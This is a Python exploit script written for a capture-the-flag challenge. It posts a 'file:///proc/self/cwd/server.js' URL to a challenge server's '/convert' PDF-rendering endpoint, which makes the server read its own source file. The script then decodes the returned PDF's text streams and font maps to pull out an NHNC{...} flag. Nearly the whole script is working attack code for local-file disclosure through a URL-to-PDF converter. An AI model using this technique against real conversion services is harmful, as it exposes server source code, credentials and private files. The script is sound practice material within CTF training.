#!/usr/bin/env python3
from pathlib import Path
import re
import sys
import urllib.parse
import urllib.request
import zlib

BASE = "http://txg.chal2.teagod.tech:8722"
ATTEMPT = Path(__file__).resolve().parent
PDF = ATTEMPT / "verify_server_js.pdf"


def extract_pdf_textish(pdf):
    chunks = [pdf.decode("latin-1", "ignore")]
    streams = []
    pos = 0
    while True:
        stream = pdf.find(b"stream", pos)
        if stream < 0:
            break
        start = stream + len(b"stream")
        if pdf[start:start + 2] == b"\r\n":
            start += 2
        elif pdf[start:start + 1] in (b"\r", b"\n"):
            start += 1
        end = pdf.find(b"endstream", start)
        if end < 0:
            break
        raw = pdf[start:end].strip(b"\r\n")
        header = pdf[max(0, stream - 300):stream]
        if b"FlateDecode" in header:
            try:
                raw = zlib.decompress(raw)
            except Exception:
                pass
        streams.append(raw)
        chunks.append(raw.decode("latin-1", "ignore"))
        pos = end + len(b"endstream")
    cmap = {}
    for raw in streams:
        text = raw.decode("latin-1", "ignore")
        for block in re.findall(r"beginbfchar(.*?)endbfchar", text, flags=re.S):
            for src, dst in re.findall(r"<([0-9A-Fa-f]+)>\s*<([0-9A-Fa-f]+)>", block):
                cmap[int(src, 16)] = chr(int(dst, 16))
        for block in re.findall(r"beginbfrange(.*?)endbfrange", text, flags=re.S):
            for start, end, dst in re.findall(r"<([0-9A-Fa-f]+)>\s*<([0-9A-Fa-f]+)>\s*<([0-9A-Fa-f]+)>", block):
                start_i = int(start, 16)
                end_i = int(end, 16)
                dst_i = int(dst, 16)
                for code in range(start_i, end_i + 1):
                    cmap[code] = chr(dst_i + code - start_i)
    if cmap:
        decoded = []
        for raw in streams:
            text = raw.decode("latin-1", "ignore")
            for hexstr in re.findall(r"<([0-9A-Fa-f]{4,})>\s*Tj", text):
                chars = []
                for i in range(0, len(hexstr) - 3, 4):
                    code = int(hexstr[i:i + 4], 16)
                    chars.append(cmap.get(code, ""))
                if chars:
                    decoded.append("".join(chars))
        chunks.append("\n".join(decoded))
    return "\n".join(chunks)


def main():
    data = urllib.parse.urlencode({"url": "file:///proc/self/cwd/server.js"}).encode()
    req = urllib.request.Request(
        BASE + "/convert",
        data=data,
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=50) as r:
        body = r.read()
    PDF.write_bytes(body)
    if not body.startswith(b"%PDF"):
        print(body[:1000].decode("utf-8", "replace"))
        return 1
    text = extract_pdf_textish(body)
    m = re.search(r"NHNC\{[^}\r\n]*\}", text)
    if not m:
        print(text[:2000])
        return 1
    print(m.group(0))
    return 0


if __name__ == "__main__":
    sys.exit(main())
